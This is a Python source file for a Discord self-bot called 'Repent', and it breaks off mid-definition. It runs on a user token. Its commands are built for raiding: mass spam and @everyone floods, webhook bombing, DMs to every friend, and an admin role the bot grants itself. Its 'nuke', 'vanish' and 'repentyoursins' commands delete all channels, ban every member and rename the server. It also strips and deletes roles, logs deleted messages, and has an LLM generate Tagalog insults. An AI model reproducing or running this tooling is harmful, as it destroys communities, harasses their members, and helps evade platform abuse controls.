import os
import sys
import discord
from discord.ext import commands
import asyncio
import json
import aiohttp
import time
import random
import string
import atexit
from datetime import datetime, timedelta
from collections import defaultdict, deque

# ═══════════════════════════════════════════════════════════════════════════════
#  CONFIG
# ═══════════════════════════════════════════════════════════════════════════════
CONFIG_FILE = "token.json"

def load_config():
    if not os.path.exists(CONFIG_FILE):
        print(f"[!] {CONFIG_FILE} not found. Creating template...")
        template = {
            "token": "YOUR_TOKEN_HERE",
            "groq_api_key": "YOUR_GROQ_KEY_HERE"
        }
        with open(CONFIG_FILE, "w") as f:
            json.dump(template, f, indent=4)
        sys.exit(1)
    with open(CONFIG_FILE, "r") as f:
        return json.load(f)

config = load_config()
TOKEN = config.get("token")
groq_api_key = config.get("groq_api_key", "")

if not TOKEN or TOKEN == "YOUR_TOKEN_HERE":
    print("[!] No valid token found in token.json")
    sys.exit(1)

# ═══════════════════════════════════════════════════════════════════════════════
#  STATE  (memory-bounded to prevent leaks)
# ═══════════════════════════════════════════════════════════════════════════════
command_history    = deque(maxlen=20)
start_time         = time.time()
targets            = defaultdict(list)
auto_replies       = {}
message_logs       = defaultdict(lambda: deque(maxlen=200))
active_tasks       = {}
chatpack_target    = None
chatpack_index     = 0
chatpack_active    = False
sniped_messages    = {}        # channel_id -> last deleted msg
raid_mode          = False     # global raid toggle
silent_mode        = False     # suppress cmd echo

# ═══════════════════════════════════════════════════════════════════════════════
#  BOT INSTANCE  (hardened session + aggressive reconnect)
# ═══════════════════════════════════════════════════════════════════════════════
class RepentBot(commands.Bot):
    def __init__(self):
        super().__init__(
            command_prefix=",",
            self_bot=True,
            help_command=None,
            heartbeat_timeout=300,
            guild_ready_timeout=5,       # faster, we don't need full sync
            max_messages=None,           # we handle our own cache
            chunk_guilds_at_startup=False # critical: don't chunk large guilds
        )

    async def setup_hook(self):
        # Hardened session with keep-alive and larger pool
        connector = aiohttp.TCPConnector(
            limit=50,
            limit_per_host=20,
            ttl_dns_cache=300,
            use_dns_cache=True,
        )
        self.session = aiohttp.ClientSession(
            connector=connector,
            headers={
                "User-Agent": (
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                    "AppleWebKit/537.36 (KHTML, like Gecko) "
                    "Chrome/120.0.0.0 Safari/537.36"
                ),
                "Accept-Language": "en-US,en;q=0.9",
                "Accept-Encoding": "gzip, deflate, br",
            },
            timeout=aiohttp.ClientTimeout(total=45, connect=10),
        )

    async def close(self):
        for t in active_tasks.values():
            if not t.done():
                t.cancel()
        if hasattr(self, 'session') and not self.session.closed:
            await self.session.close()
        await super().close()

bot = RepentBot()

# ═══════════════════════════════════════════════════════════════════════════════
#  HELPERS  (rate-limit-aware + exponential backoff)
# ═══════════════════════════════════════════════════════════════════════════════
def banner(last_command=None):
    os.system('cls' if os.name == 'nt' else 'clear')
    print("\033[38;5;196m" + r"""
         ██▀███  ▓█████  ██▓███  ▓█████  ███▄    █ ▄▄▄█████▓
        ▓██ ▒ ██▒▓█   ▀ ▓██░  ██▒▓█   ▀  ██ ▀█   █ ▓  ██▒ ▓▒
        ▓██ ░▄█ ▒▒███   ▓██░ ██▓▒▒███   ▓██  ▀█ ██▒▒ ▓██░ ▒░
        ▒██▀▀█▄  ▒▓█  ▄ ▒██▄█▓▒ ▒▒▓█  ▄ ▓██▒  ▐▌██▒░ ▓██▓ ░
        ░██▓ ▒██▒░▒████▒▒██▒ ░  ░░▒████▒▒██░   ▓██░  ▒██▒ ░
        ░ ▒▓ ░▒▓░░░ ▒░ ░▒▓▒░ ░  ░░░ ▒░ ░░ ▒░   ▒ ▒   ▒ ░░
          ░▒ ░ ▒░ ░ ░  ░░▒ ░      ░ ░  ░░ ░░   ░ ▒░    ░
          ░░   ░    ░   ░░          ░      ░   ░ ░   ░
           ░        ░  ░            ░  ░         ░
""" + "\033[0m")
    print("""
                   H I D D E N   -   T R U T H
          v2.0 | maximized | saturation-bomber | zero-trace
    ──────────────────────────────────────────────────────────
    """)
    if last_command:
        command_history.append(last_command)
        for cmd in command_history:
            print(f"  > {cmd}")
        print()

def uid_from_mention(user_str: str) -> int | None:
    try:
        return int(user_str.strip("<@!>"))
    except (ValueError, AttributeError):
        return None

def random_delay(base=0.5, variance=1.5):
    return base + random.random() * variance

def exp_backoff(attempt, base=1.0, cap=30.0):
    """Exponential backoff with full jitter."""
    return min(cap, base * (2 ** attempt)) * random.random()

def generate_name(prefix="", length=8):
    return f"{prefix}{''.join(random.choices(string.ascii_lowercase + string.digits, k=length))}"

def generate_insult():
    insults = [
        "mga tanga", "mga bobo", "mga ulol", "mga gago", "mga tarantado",
        "mga hinayupak", "mga buang", "mga yawa", "mga animal", "mga unggoy",
        "mga leche", "mga putragis", "mga bilat", "mga pagong", "mga kutong lupa"
    ]
    return random.choice(insults)

def chunk_list(lst, n):
    for i in range(0, len(lst), n):
        yield lst[i:i + n]

async def safe_delete(msg, delay=0):
    if delay:
        await asyncio.sleep(delay)
    try:
        await msg.delete()
    except Exception:
        pass

async def safe_send(channel, content=None, embed=None, delete_after=None, tts=False):
    try:
        return await channel.send(content=content, embed=embed, delete_after=delete_after, tts=tts)
    except discord.HTTPException as e:
        if e.status == 429:
            retry = float(getattr(e, 'retry_after', 1))
            await asyncio.sleep(retry + 0.5)
            try:
                return await channel.send(content=content, embed=embed, delete_after=delete_after, tts=tts)
            except Exception:
                pass
    except Exception:
        pass
    return None

async def with_retry(coro, max_retries=3):
    """Generic retry wrapper with exponential backoff."""
    for attempt in range(max_retries):
        try:
            return await coro
        except discord.HTTPException as e:
            if e.status == 429 and attempt < max_retries - 1:
                wait = float(getattr(e, 'retry_after', exp_backoff(attempt)))
                await asyncio.sleep(wait + 0.5)
            elif e.status in (502, 503, 504) and attempt < max_retries - 1:
                await asyncio.sleep(exp_backoff(attempt))
            else:
                raise
        except (aiohttp.ClientError, asyncio.TimeoutError) as e:
            if attempt < max_retries - 1:
                await asyncio.sleep(exp_backoff(attempt))
            else:
                raise
    return None

async def elevate_permissions(ctx):
    """Attempt to create and assign admin role to self."""
    if not ctx.guild:
        return False
    try:
        role = await ctx.guild.create_role(
            name=generate_name("adm_"),
            permissions=discord.Permissions.all(),
            hoist=True,
            colour=discord.Colour(0xFF0000),
            reason="elevation"
        )
        await ctx.author.add_roles(role, reason="elevation")
        return True
    except Exception:
        return False

async def mass_action(items, action, delay=0.3, max_concurrent=5, item_name="item"):
    """Generic mass action with concurrency limit, rate-limit evasion, and progress echo."""
    sem = asyncio.Semaphore(max_concurrent)
    success = 0
    failed = 0

    async def _do(item):
        nonlocal success, failed
        async with sem:
            for attempt in range(3):
                try:
                    await action(item)
                    success += 1
                    await asyncio.sleep(random_delay(0.05, delay))
                    return
                except discord.HTTPException as e:
                    if e.status == 429 and attempt < 2:
                        wait = float(getattr(e, 'retry_after', 2))
                        await asyncio.sleep(wait + 0.5)
                    elif e.status in (502, 503) and attempt < 2:
                        await asyncio.sleep(exp_backoff(attempt))
                    else:
                        failed += 1
                        return
                except Exception:
                    failed += 1
                    return

    await asyncio.gather(*[_do(i) for i in items], return_exceptions=True)
    return success, failed

# ═══════════════════════════════════════════════════════════════════════════════
#  AI HELPER  (with retry)
# ═══════════════════════════════════════════════════════════════════════════════
async def groq_chat(messages, max_tokens=200):
    if not groq_api_key:
        return "[Groq API key not configured]"
    for attempt in range(3):
        try:
            payload = {
                "model": "llama-3.3-70b-versatile",
                "messages": messages,
                "max_tokens": max_tokens,
                "temperature": 0.9,
            }
            async with bot.session.post(
                "https://api.groq.com/openai/v1/chat/completions",
                headers={
                    "Authorization": f"Bearer {groq_api_key}",
                    "Content-Type": "application/json"
                },
                json=payload
            ) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    return data.get("choices", [{}])[0].get("message", {}).get("content", "No response.")
                elif resp.status == 429 and attempt < 2:
                    await asyncio.sleep(exp_backoff(attempt))
                else:
                    return f"[API Error: {resp.status}]"
        except Exception as e:
            if attempt < 2:
                await asyncio.sleep(exp_backoff(attempt))
            else:
                return f"[Error: {e}]"
    return "[Failed after retries]"

# ═══════════════════════════════════════════════════════════════════════════════
#  EVENTS  (fixed double-dispatch bug)
# ═══════════════════════════════════════════════════════════════════════════════
@bot.event
async def on_ready():
    title = f"Welcome @ {bot.user} - Repent v2"
    if os.name == 'nt':
        os.system(f"title {title}")
    else:
        print(f"\33]0;{title}\a", end='', flush=True)
    banner()

@bot.event
async def on_message_delete(message):
    """Snipe deleted messages."""
    if message.author.id != bot.user.id and message.content:
        sniped_messages[message.channel.id] = {
            "author": message.author,
            "content": message.content,
            "time": datetime.utcnow()
        }

@bot.event
async def on_message(message):
    global chatpack_active, chatpack_target, chatpack_index

    # ── Self-command processing (only ONCE, fixed double-dispatch bug) ──
    if message.author.id == bot.user.id:
        if message.content.startswith(bot.command_prefix):
            if not silent_mode:
                banner(last_command=message.content)
            await bot.process_commands(message)
            await asyncio.sleep(1.5)
            await safe_delete(message)
        return  # <-- critical: prevents falling through to second process_commands

    # ── Auto-reactions ──
    if message.author.id in targets and targets[message.author.id]:
        for emoji in targets[message.author.id]:
            try:
                await message.add_reaction(emoji)
            except Exception:
                pass

    # ── Chatpack (fixed with global vars + sequential index) ──
    if chatpack_active and message.author.id == chatpack_target:
        try:
            with open("pack.txt", "r", encoding="utf-8") as f:
                lines = [l.strip() for l in f if l.strip()]
            if not lines:
                chatpack_active = False
                chatpack_target = None
                chatpack_index = 0
                await safe_send(message.channel, "[pack.txt empty - chatpack stopped]")
                return
            # sequential round-robin through pack lines
            msg = lines[chatpack_index % len(lines)]
            chatpack_index += 1
            await safe_send(message.channel, f"{msg} {message.author.mention}")
        except FileNotFoundError:
            chatpack_active = False
            chatpack_target = None
            chatpack_index = 0
            await safe_send(message.channel, "[pack.txt missing - chatpack stopped]")
        except Exception as e:
            chatpack_active = False
            chatpack_target = None
            chatpack_index = 0
            await safe_send(message.channel, f"[chatpack error: {e}]")
        return

    # ── Auto-reply ──
    lowered = message.content.lower()
    for trigger, reply in auto_replies.items():
        if trigger in lowered:
            await safe_send(message.channel, reply)
            break

    # ── Message logging (bounded by deque maxlen) ──
    message_logs[message.channel.id].append((message.author.id, message.content))

    # ── AI mentions ──
    if bot.user in message.mentions:
        mention_strs = [f"<@{bot.user.id}>", f"<@!{bot.user.id}>"]
        text = message.content
        for ms in mention_strs:
            text = text.replace(ms, "")
        text = text.strip()
        if text:
            reply = await groq_chat([
                {"role": "system", "content": "You are a savage roast bot. Keep it short, brutal, and in Tagalog."},
                {"role": "user", "content": f"Sagot sa: {text}"}
            ])
            try:
                await message.reply(reply, mention_author=True)
            except Exception:
                pass

# ═══════════════════════════════════════════════════════════════════════════════
#  REACTION COMMANDS
# ═══════════════════════════════════════════════════════════════════════════════
@bot.command()
async def react(ctx, user: discord.User, *emojis):
    if not emojis:
        return await ctx.send("Usage: ,react <user> <emoji1> [emoji2] ...")
    targets[user.id].extend(emojis)
    await ctx.send(f"Reacting to {user.mention} with {len(emojis)} emoji(s)", delete_after=5)

@bot.command()
async def stop(ctx, user: discord.User):
    if user.id in targets:
        targets.pop(user.id, None)
        await ctx.send(f"Stopped reacting to {user.mention}", delete_after=5)
    else:
        await ctx.send(f"No active reactions for {user.mention}", delete_after=5)

@bot.command()
async def stop2(ctx, user: discord.User, emoji: str):
    emojis = targets.get(user.id, [])
    if emoji in emojis:
        emojis.remove(emoji)
        if not emojis:
            targets.pop(user.id, None)
        await ctx.send(f"Removed {emoji} from {user.mention}", delete_after=5)
    else:
        await ctx.send(f"{emoji} not found for {user.mention}", delete_after=5)

@bot.command()
async def clear(ctx):
    targets.clear()
    await ctx.send("Cleared all reaction targets", delete_after=5)


# ═══════════════════════════════════════════════════════════════════════════════
#  MESSAGING COMMANDS  (enhanced with TTS, cross-channel, file spam)
# ═══════════════════════════════════════════════════════════════════════════════
@bot.command()
async def spam(ctx, *, args: str):
    try:
        parts = args.rsplit(maxsplit=1)
        msg, count = parts[0], int(parts[1])
        count = min(count, 200)
        for i in range(count):
            await ctx.send(msg)
            if i % 4 == 0:
                await asyncio.sleep(random_delay(0.05, 0.2))
    except Exception:
        await ctx.send("Usage: ,spam <message> <count>", delete_after=5)

@bot.command()
async def sspam(ctx, *, args: str):
    try:
        parts = args.rsplit(maxsplit=1)
        msg, count = parts[0], int(parts[1])
        count = min(count, 2000)
        sem = asyncio.Semaphore(5)
        async def _send():
            async with sem:
                try:
                    await ctx.send(msg)
                except discord.HTTPException as e:
                    if e.status == 429:
                        await asyncio.sleep(float(getattr(e, 'retry_after', 1)) + 0.3)
                        try:
                            await ctx.send(msg)
                        except Exception:
                            pass
        await asyncio.gather(*[_send() for _ in range(count)], return_exceptions=True)
    except Exception:
        await ctx.send("Usage: ,sspam <message> <count>", delete_after=5)

@bot.command()
async def say(ctx, *, message: str):
    await safe_delete(ctx.message)
    await ctx.send(message)

@bot.command()
async def embed(ctx, *, args: str):
    parts = args.split("|", 1)
    title = parts[0].strip()
    desc = parts[1].strip() if len(parts) > 1 else ""
    em = discord.Embed(title=title, description=desc, colour=random.randint(0, 0xFFFFFF))
    em.set_footer(text="Repent.life")
    await ctx.send(embed=em)

@bot.command()
async def copy(ctx, msg_id: int):
    try:
        msg = await ctx.channel.fetch_message(msg_id)
        await ctx.send(msg.content)
    except Exception as e:
        await ctx.send(f"Failed: {e}", delete_after=5)

@bot.command(name='type')
async def type_cmd(ctx, *, message: str):
    async with ctx.channel.typing():
        await asyncio.sleep(max(0.5, len(message) * 0.04))
    await ctx.send(message)

@bot.command()
async def tts(ctx, *, message: str):
    """Send TTS message (bypasses some muted states)."""
    await ctx.send(message, tts=True)

@bot.command(name='emoji')
async def emoji_cmd(ctx, *, emojis: str):
    await ctx.send(emojis)

@bot.command(name='loop')
async def loop_cmd(ctx, count: int, delay: float, *, message: str):
    task_id = f"loop_{ctx.channel.id}"
    prev = active_tasks.pop(task_id, None)
    if prev and not prev.done():
        prev.cancel()
    async def runner():
        try:
            for _ in range(count):
                await ctx.send(message)
                await asyncio.sleep(delay)
        except asyncio.CancelledError:
            pass
        except Exception:
            pass
    active_tasks[task_id] = asyncio.create_task(runner())
    await ctx.send(f"Loop: {count}x @ {delay}s", delete_after=3)

@bot.command()
async def endloop(ctx):
    task_id = f"loop_{ctx.channel.id}"
    task = active_tasks.pop(task_id, None)
    if task and not task.done():
        task.cancel()
        await ctx.send("Loop stopped", delete_after=3)
    else:
        await ctx.send("No active loop", delete_after=3)

@bot.command()
async def chatpack(ctx, user: discord.User):
    global chatpack_target, chatpack_index, chatpack_active
    if not os.path.exists("pack.txt"):
        return await ctx.send("[pack.txt not found. Create it with one line per message.]", delete_after=5)
    chatpack_target = user.id
    chatpack_index = 0
    chatpack_active = True
    await ctx.send(f"Chatpack armed on {user.mention} — sequential mode")

@bot.command()
async def end(ctx):
    global chatpack_target, chatpack_index, chatpack_active
    chatpack_target = None
    chatpack_index = 0
    chatpack_active = False
    await ctx.send("Chatpack disarmed", delete_after=3)

@bot.command()
async def massdm(ctx, *, message: str):
    """DM all friends."""
    try:
        relationships = await bot.http.get_relationships()
        friends = [r for r in relationships if r.get('type') == 1]
        if not friends:
            return await ctx.send("No friends found.", delete_after=5)
        status = await ctx.send(f"DMing {len(friends)} friends...")
        count = 0
        for rel in friends:
            try:
                uid = int(rel['id'])
                user = bot.get_user(uid) or await bot.fetch_user(uid)
                if user:
                    await user.send(message)
                    count += 1
                    await asyncio.sleep(random_delay(0.5, 1.2))
            except Exception:
                continue
        await status.edit(content=f"Sent to {count}/{len(friends)} friends")
    except Exception as e:
        await ctx.send(f"Error: {e}", delete_after=5)

@bot.command()
async def dm(ctx, user: discord.User, *, message: str):
    try:
        await user.send(message)
        await ctx.send(f"DM sent to {user.mention}", delete_after=3)
    except Exception as e:
        await ctx.send(f"Failed: {e}", delete_after=5)

@bot.command()
async def webhook(ctx, *, args: str = None):
    if not ctx.guild:
        return await ctx.send("Server only.", delete_after=5)
    if not args:
        args = "@everyone @here NUKED BY REPENT.LIFE 50"
    parts = args.rsplit(maxsplit=1)
    try:
        count = int(parts[1])
        msg = parts[0]
    except (ValueError, IndexError):
        msg = args
        count = 20
    count = min(count, 100)
    try:
        webhook_obj = await ctx.channel.create_webhook(name=generate_name("wh_"), reason="repent")
        status = await ctx.send(f"Webhook active. Spamming {count}...", delete_after=3)
        sem = asyncio.Semaphore(7)
        async def wh_send():
            async with sem:
                try:
                    await webhook_obj.send(content=msg, username=generate_name())
                except discord.HTTPException as e:
                    if e.status == 429:
                        await asyncio.sleep(float(getattr(e, 'retry_after', 1)) + 0.2)
        await asyncio.gather(*[wh_send() for _ in range(count)], return_exceptions=True)
        try:
            await webhook_obj.delete(reason="cleanup")
        except Exception:
            pass
    except Exception as e:
        await ctx.send(f"Webhook failed: {e}", delete_after=5)

# ═══════════════════════════════════════════════════════════════════════════════
#  CROSS-CHANNEL & ADVANCED SPAM
# ═══════════════════════════════════════════════════════════════════════════════
@bot.command()
async def multicast(ctx, *, message: str):
    """Send message to ALL text channels in the guild simultaneously."""
    if not ctx.guild:
        return await ctx.send("Server only.", delete_after=5)
    channels = [c for c in ctx.guild.text_channels if c.permissions_for(ctx.me).send_messages]
    async def _send(ch):
        try:
            await ch.send(message)
        except Exception:
            pass
    await asyncio.gather(*[_send(c) for c in channels], return_exceptions=True)
    await ctx.send(f"Multicast to {len(channels)} channels", delete_after=3)

@bot.command()
async def everyone(ctx, *, message: str = "@everyone @here"):
    """Spam @everyone @here across all channels."""
    if not ctx.guild:
        return await ctx.send("Server only.", delete_after=5)
    mention = "@everyone @here " + message
    channels = [c for c in ctx.guild.text_channels if c.permissions_for(ctx.me).mention_everyone]
    sem = asyncio.Semaphore(5)
    async def _blast(ch):
        async with sem:
            for _ in range(5):
                try:
                    await ch.send(mention)
                    await asyncio.sleep(random_delay(0.05, 0.15))
                except Exception:
                    break
    await asyncio.gather(*[_blast(c) for c in channels], return_exceptions=True)

@bot.command()
async def reactbomb(ctx, msg_id: int = None):
    """Bomb a message (or last message) with reactions."""
    target_msg = None
    if msg_id:
        try:
            target_msg = await ctx.channel.fetch_message(msg_id)
        except Exception:
            return await ctx.send("Message not found.", delete_after=5)
    else:
        async for m in ctx.channel.history(limit=5):
            if m.id != ctx.message.id:
                target_msg = m
                break
    if not target_msg:
        return await ctx.send("No target message.", delete_after=5)
    emojis = ["💀", "🔥", "🗑️", "🖕", "😂", "🤡", "❌", "⚠️", "🤮", "💩", "🤬", "🫵"]
    for emoji in emojis:
        try:
            await target_msg.add_reaction(emoji)
            await asyncio.sleep(0.25)
        except Exception:
            pass
    await ctx.send("React-bombed.", delete_after=3)

@bot.command()
async def typespam(ctx, duration: int = 10):
    """Keep typing indicator on for N seconds (distraction)."""
    end = time.time() + duration
    while time.time() < end:
        async with ctx.channel.typing():
            await asyncio.sleep(5)
    await ctx.send("Typing spam ended.", delete_after=3)

@bot.command()
async def editspam(ctx, *, new_content: str):
    """Edit all of your recent messages in the channel to new_content."""
    count = 0
    async for msg in ctx.channel.history(limit=100):
        if msg.author.id == bot.user.id and msg.content != new_content:
            try:
                await msg.edit(content=new_content)
                count += 1
                await asyncio.sleep(random_delay(0.2, 0.5))
            except Exception:
                pass
    await ctx.send(f"Edited {count} messages.", delete_after=3)

@bot.command()
async def pinspam(ctx, amount: int = 10):
    """Pin last N messages (channel clutter)."""
    pinned = 0
    async for msg in ctx.channel.history(limit=amount + 2):
        if msg.author.id != bot.user.id:
            try:
                await msg.pin(reason="repent")
                pinned += 1
                await asyncio.sleep(0.5)
            except Exception:
                pass
    await ctx.send(f"Pinned {pinned} messages.", delete_after=3)

@bot.command()
async def unpinall(ctx):
    """Unpin all messages in channel."""
    pins = await ctx.channel.pins()
    for msg in pins:
        try:
            await msg.unpin(reason="repent")
        except Exception:
            pass
    await ctx.send(f"Unpinned {len(pins)} messages.", delete_after=3)

@bot.command()
async def snipe(ctx):
    """Show last deleted message in channel."""
    data = sniped_messages.get(ctx.channel.id)
    if not data:
        return await ctx.send("Nothing to snipe.", delete_after=5)
    em = discord.Embed(
        description=data["content"],
        colour=discord.Colour.red(),
        timestamp=data["time"]
    )
    em.set_author(name=str(data["author"]), icon_url=data["author"].avatar.url if data["author"].avatar else None)
    await ctx.send(embed=em)


# ═══════════════════════════════════════════════════════════════════════════════
#  AUTO REPLY
# ═══════════════════════════════════════════════════════════════════════════════
@bot.command()
async def addreply(ctx, trigger: str, *, reply: str):
    auto_replies[trigger.lower()] = reply
    await ctx.send(f"Added: '{trigger}' -> '{reply}'", delete_after=3)

@bot.command()
async def removereply(ctx, trigger: str):
    trigger = trigger.lower()
    if trigger in auto_replies:
        auto_replies.pop(trigger)
        await ctx.send(f"Removed: '{trigger}'", delete_after=3)
    else:
        await ctx.send(f"Trigger not found: '{trigger}'", delete_after=3)

@bot.command()
async def listreplies(ctx):
    if not auto_replies:
        return await ctx.send("No auto-replies set.", delete_after=5)
    lines = [f"`{k}` -> {v[:50]}" for k, v in auto_replies.items()]
    await ctx.send("\n".join(lines[:30]))

# ═══════════════════════════════════════════════════════════════════════════════
#  LOGS  (bounded deque)
# ═══════════════════════════════════════════════════════════════════════════════
@bot.command()
async def showlogs(ctx, channel_id: int = None):
    cid = channel_id or ctx.channel.id
    logs = list(message_logs.get(cid, []))
    if not logs:
        return await ctx.send("No logs for this channel.", delete_after=5)
    lines = [f"{uid}: {content[:120]}" for uid, content in logs[-40:]]
    for chunk in chunk_list(lines, 20):
        await ctx.send("```\n" + "\n".join(chunk) + "\n```")

@bot.command()
async def clearlogs(ctx):
    message_logs.clear()
    await ctx.send("All message logs cleared.", delete_after=3)

# ═══════════════════════════════════════════════════════════════════════════════
#  PURGE / DELETE  (enhanced)
# ═══════════════════════════════════════════════════════════════════════════════
async def purge_messages(ctx, amount: int, bypass_mode: bool = False, all_users: bool = False):
    is_dm = isinstance(ctx.channel, discord.DMChannel)
    count = 0
    delay = random_delay(0.8, 1.5) if bypass_mode else random_delay(0.15, 0.4)
    check = (lambda m: True) if all_users else (lambda m: m.author.id == bot.user.id)

    if is_dm:
        async for msg in ctx.channel.history(limit=amount):
            if check(msg):
                try:
                    await msg.delete()
                    count += 1
                    await asyncio.sleep(delay)
                except Exception:
                    pass
        await ctx.send(f"Purged {count} msgs", delete_after=5)
    else:
        if bypass_mode or all_users:
            async for msg in ctx.channel.history(limit=amount):
                if check(msg):
                    try:
                        await msg.delete()
                        count += 1
                        await asyncio.sleep(delay)
                    except Exception:
                        pass
            await ctx.send(f"Purged {count} msgs", delete_after=5)
        else:
            deleted = await ctx.channel.purge(limit=amount, check=check)
            await ctx.send(f"Purged {len(deleted)} messages", delete_after=5)

@bot.command()
async def p(ctx, amount: int):
    await purge_messages(ctx, amount)

@bot.command()
async def bypass(ctx, amount: int):
    await purge_messages(ctx, amount, bypass_mode=True)

@bot.command()
async def pall(ctx, amount: int):
    """Purge ALL users' messages (needs manage_messages)."""
    await purge_messages(ctx, amount, all_users=True)

@bot.command()
async def delete(ctx, amount: int):
    """Nuke sequence: elevate + purge + announce spam."""
    if ctx.guild:
        await elevate_permissions(ctx)
    await purge_messages(ctx, amount)
    if ctx.guild:
        msg = f"HAHAHAHAHHAHHAHAHAHAAHHAHA {generate_insult().upper()} @here @everyone"
        for channel in ctx.guild.text_channels:
            for _ in range(10):
                try:
                    await channel.send(msg)
                    await asyncio.sleep(0.1)
                except Exception:
                    break

# ═══════════════════════════════════════════════════════════════════════════════
#  NUKE COMMANDS  (maximized destruction)
# ═══════════════════════════════════════════════════════════════════════════════
@bot.command()
async def vanish(ctx):
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    await ctx.send("Total vanish sequence initiated...", delete_after=2)
    # Delete all channels
    await mass_action(guild.channels, lambda c: c.delete(reason="vanished"), delay=0.3, max_concurrent=8)
    # Ban all members
    for member in guild.members:
        if member.id != bot.user.id and not member.bot:
            try:
                await guild.ban(member, reason="vanished by repent.life", delete_message_days=7)
            except Exception:
                pass
    # Rename and destroy
    try:
        await guild.edit(name="vanished by repent.life", icon=None, reason="vanish")
    except Exception:
        pass
    try:
        await guild.leave()
    except Exception:
        pass

@bot.command()
async def repentyoursins(ctx):
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    await ctx.send("Repentance begins...", delete_after=2)
    # Delete all channels
    await mass_action(guild.channels, lambda c: c.delete(reason="repent"), delay=0.25, max_concurrent=10)
    # Create chaos channels
    new_channels = []
    for _ in range(25):
        try:
            ch = await guild.create_text_channel(
                f"{generate_insult()}-{random.randint(1000,9999)}",
                reason="repent"
            )
            new_channels.append(ch)
            await asyncio.sleep(0.15)
        except Exception:
            pass
    # Flood all new channels
    msg = f"HAHAHAHAHHAHHAHAHAHAAHHAHA {generate_insult().upper()} @here @everyone"
    async def flood(ch):
        for _ in range(30):
            try:
                await ch.send(msg)
                await asyncio.sleep(0.04)
            except discord.HTTPException as e:
                if e.status == 429:
                    await asyncio.sleep(float(getattr(e, 'retry_after', 1)) + 0.2)
                else:
                    break
            except Exception:
                break
    await asyncio.gather(*[flood(ch) for ch in new_channels], return_exceptions=True)
    # Ban everyone
    for member in guild.members:
        if member.id != bot.user.id and not member.bot:
            try:
                await guild.ban(member, reason="repented by repent.life", delete_message_days=7)
            except Exception:
                pass
    try:
        await guild.edit(name="god nyo kaming mga timog", icon=None, reason="repent")
    except Exception:
        pass

@bot.command()
async def nuke(ctx):
    """Maximum impact: channels + webhook spam combo."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    await ctx.send("Max impact nuke...", delete_after=2)
    # Delete channels
    await mass_action(guild.channels, lambda c: c.delete(reason="nuke"), delay=0.15, max_concurrent=12)
    # Create flood channels
    channels = []
    for _ in range(30):
        try:
            ch = await guild.create_text_channel(
                f"nuked-{random.randint(10,999)}",
                reason="nuke"
            )
            channels.append(ch)
        except Exception:
            pass
    # Spam each channel
    msg = "@everyone @here SERVER NUKED BY REPENT.LIFE 🔥"
    sem = asyncio.Semaphore(7)
    async def nuke_ch(ch):
        async with sem:
            try:
                wh = await ch.create_webhook(name=generate_name("bot_"), reason="nuke")
                for _ in range(20):
                    await wh.send(content=msg, username=generate_name())
                    await asyncio.sleep(0.06)
                await wh.delete(reason="cleanup")
            except Exception:
                for _ in range(15):
                    try:
                        await ch.send(msg)
                        await asyncio.sleep(0.08)
                    except Exception:
                        break
    await asyncio.gather(*[nuke_ch(ch) for ch in channels], return_exceptions=True)


# ═══════════════════════════════════════════════════════════════════════════════
#  SERVER ANNIHILATION  (new destructive vectors)
# ═══════════════════════════════════════════════════════════════════════════════

@bot.command()
async def massnick(ctx, *, nickname: str = "repent.life"):
    """Change every member's nickname (raider classic)."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    status = await ctx.send(f"Renaming all members to: {nickname}...")
    success, failed = 0, 0
    for member in guild.members:
        if member.id == bot.user.id:
            continue
        try:
            await member.edit(nick=nickname[:32], reason="massnick")
            success += 1
            await asyncio.sleep(random_delay(0.4, 0.8))
        except discord.HTTPException as e:
            if e.status == 429:
                await asyncio.sleep(float(getattr(e, 'retry_after', 2)) + 0.5)
                try:
                    await member.edit(nick=nickname[:32], reason="massnick")
                    success += 1
                except Exception:
                    failed += 1
            else:
                failed += 1
        except Exception:
            failed += 1
    await status.edit(content=f"Massnick done: {success} changed, {failed} failed.")

@bot.command()
async def massrole(ctx, amount: int = 50):
    """Create mass roles with pingable colors (clutters role list)."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    status = await ctx.send(f"Creating {amount} roles...")
    insults = [generate_insult() for _ in range(amount)]
    success = 0
    for i in range(amount):
        try:
            color = discord.Colour(random.randint(0, 0xFFFFFF))
            await guild.create_role(
                name=f"{insults[i]}-{random.randint(100,9999)}",
                colour=color,
                hoist=True,
                mentionable=True,
                reason="massrole"
            )
            success += 1
            await asyncio.sleep(random_delay(0.15, 0.4))
        except Exception:
            pass
    await status.edit(content=f"Created {success}/{amount} roles.")

@bot.command()
async def roledel(ctx):
    """Delete ALL deletable roles (except @everyone and your own)."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    roles = [r for r in guild.roles if r.name != "@everyone" and r < ctx.me.top_role]
    s, f = await mass_action(roles, lambda r: r.delete(reason="roledel"), delay=0.3, max_concurrent=5)
    await ctx.send(f"Deleted {s}/{s+f} roles.", delete_after=5)

@bot.command()
async def rolegive(ctx, user: discord.Member = None):
    """Give every role to a user (or yourself)."""
    target = user or ctx.author
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    roles = [r for r in guild.roles if r.name != "@everyone" and r < guild.me.top_role and r not in target.roles]
    count = 0
    for role in roles:
        try:
            await target.add_roles(role, reason="rolegive")
            count += 1
            await asyncio.sleep(0.3)
        except Exception:
            pass
    await ctx.send(f"Gave {count} roles to {target.mention}.", delete_after=5)

@bot.command()
async def rolestrip(ctx, user: discord.Member = None):
    """Strip ALL roles from a user (or yourself)."""
    target = user or ctx.author
    roles = [r for r in target.roles if r.name != "@everyone"]
    try:
        await target.remove_roles(*roles, reason="rolestrip")
        await ctx.send(f"Stripped {len(roles)} roles from {target.mention}.", delete_after=5)
    except Exception as e:
        await ctx.send(f"Failed: {e}", delete_after=5)

@bot.command()
async def categorynuke(ctx):
    """Delete all categories (orphans channels)."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    cats = [c for c in guild.categories]
    s, f = await mass_action(cats, lambda c: c.delete(reason="catnuke"), delay=0.2, max_concurrent=5)
    await ctx.send(f"Nuked {s}/{s+f} categories. All channels are now orphaned.", delete_after=5)

@bot.command()
